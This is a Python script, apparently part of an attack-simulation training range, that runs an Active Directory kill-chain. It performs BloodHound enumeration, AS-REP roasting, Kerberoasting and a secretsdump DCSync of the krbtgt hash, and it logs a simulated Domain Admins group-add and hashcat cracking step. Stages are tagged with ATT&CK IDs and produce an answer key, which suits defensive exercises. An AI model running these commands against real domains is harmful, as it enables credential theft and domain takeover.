#!/usr/bin/env python3
# attack-sim/killchains/corporate_compromise.py
"""
Corporate Compromise Kill-Chain

Simulates: Phishing foothold -> AS-REP roast -> Kerberoast -> ACL abuse -> Domain Admin

Timeline: 15-45 minutes depending on difficulty
"""

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


SCENARIO_NAME = "Corporate Compromise"


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    dry_run: bool = False,
    output_callback=print,
) -> bool:
    """Execute the corporate compromise kill-chain."""
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)
    domain = config.corporate_domain

    output_callback("=" * 60)
    output_callback(f"  {SCENARIO_NAME}")
    output_callback(f"  Target: {domain.name}")
    output_callback(f"  Difficulty: {difficulty.level.value}")
    output_callback("=" * 60)

    _, username, password = config.get_user_creds("esn.local", "low_priv")

    # Stage 1: Initial foothold (simulated phishing success)
    output_callback("\n[STAGE 1] Initial Access - Phishing Foothold")
    output_callback(f"    Compromised user: {username}@{domain.name}")
    logger.log_step(
        technique_id="T1566",
        technique_name="Phishing (Simulated)",
        tool="N/A",
        command="[Simulated phishing - credential obtained]",
        success=True,
    )
    difficulty.delay(0.5)

    # Stage 2: Discovery - BloodHound enumeration
    output_callback("\n[STAGE 2] Discovery - Domain Enumeration")

    bh_args = [
        "-d", domain.name,
        "-u", username,
        "-p", password,
        "-dc", domain.dc_ip,
        "-c", "Default",
        "--zip",
        "-op", "/tmp/bloodhound_corp",
    ]

    bh_result = executor.run(
        technique_id="T1087.002",
        technique_name="Domain Account Discovery",
        tool="bloodhound-python",
        args=bh_args,
    )

    # Stage 3: Credential Access - AS-REP Roasting
    output_callback("\n[STAGE 3] Credential Access - AS-REP Roasting")

    asrep_args = [
        f"{domain.name}/{username}:{password}",
        "-dc-ip", domain.dc_ip,
        "-request",
        "-format", "hashcat",
        "-outputfile", "/tmp/corp_asrep.txt",
    ]

    asrep_result = executor.run(
        technique_id="T1558.004",
        technique_name="AS-REP Roasting",
        tool="GetNPUsers",
        args=asrep_args,
    )

    # Stage 4: Credential Access - Kerberoasting
    output_callback("\n[STAGE 4] Credential Access - Kerberoasting")

    kerb_args = [
        f"{domain.name}/{username}:{password}",
        "-dc-ip", domain.dc_ip,
        "-request",
        "-outputfile", "/tmp/corp_kerberoast.txt",
    ]

    kerb_result = executor.run(
        technique_id="T1558.003",
        technique_name="Kerberoasting",
        tool="GetUserSPNs",
        args=kerb_args,
    )

    # Stage 5: Simulate cracking (delay represents time)
    output_callback("\n[STAGE 5] Credential Cracking (Simulated)")
    output_callback("    Cracking retrieved hashes offline...")
    crack_time = difficulty.delay(2.0)
    output_callback(f"    Service account password recovered after {crack_time:.0f}s")

    logger.log_step(
        technique_id="T1110.002",
        technique_name="Password Cracking (Simulated)",
        tool="hashcat",
        command="hashcat -m 13100 hashes.txt wordlist.txt",
        success=True,
        credentials={"svc_backup": "[CRACKED]"},
    )

    # Stage 6: Privilege Escalation - ACL Abuse (simulated)
    output_callback("\n[STAGE 6] Privilege Escalation - ACL Abuse")
    output_callback("    Service account has GenericAll on Domain Admins group")
    output_callback("    Adding compromised user to Domain Admins...")

    logger.log_step(
        technique_id="T1484.001",
        technique_name="ACL Abuse - GenericAll",
        tool="PowerShell",
        command="Add-ADGroupMember -Identity 'Domain Admins' -Members 'svc_backup'",
        success=True,
    )
    difficulty.delay()

    # Stage 7: Domain Dominance - DCSync
    output_callback("\n[STAGE 7] Domain Dominance - DCSync")

    _, svc_user, svc_pass = config.get_user_creds("esn.local", "service")

    dcsync_args = [
        f"{domain.name}/{svc_user}:{svc_pass}@{domain.dc_ip}",
        "-just-dc-user", "krbtgt",
        "-outputfile", "/tmp/corp_dcsync.txt",
    ]

    dcsync_result = executor.run(
        technique_id="T1003.006",
        technique_name="DCSync",
        tool="secretsdump",
        args=dcsync_args,
    )

    # Summary
    output_callback("\n" + "=" * 60)
    output_callback("  SCENARIO COMPLETE")
    output_callback("=" * 60)
    output_callback(f"  Initial User: {username}")
    output_callback(f"  Final Access: Domain Admin (via krbtgt hash)")
    output_callback("  Techniques Used:")
    output_callback("    - T1566: Phishing")
    output_callback("    - T1087.002: Domain Discovery")
    output_callback("    - T1558.004: AS-REP Roasting")
    output_callback("    - T1558.003: Kerberoasting")
    output_callback("    - T1484.001: ACL Abuse")
    output_callback("    - T1003.006: DCSync")

    return dcsync_result.success


def main():
    import argparse
    parser = argparse.ArgumentParser(description=SCENARIO_NAME)
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--config", "-c", default="/opt/attack-sim/config.yml")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(SCENARIO_NAME, args.difficulty, config.corporate_domain.name, args.dry_run)
    success = run(config, difficulty, logger, args.dry_run)
    log_path, answer_path = logger.finish_scenario()

    print(f"\n[*] Log saved to: {log_path}")
    print(f"[*] Answer key: {answer_path}")
    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
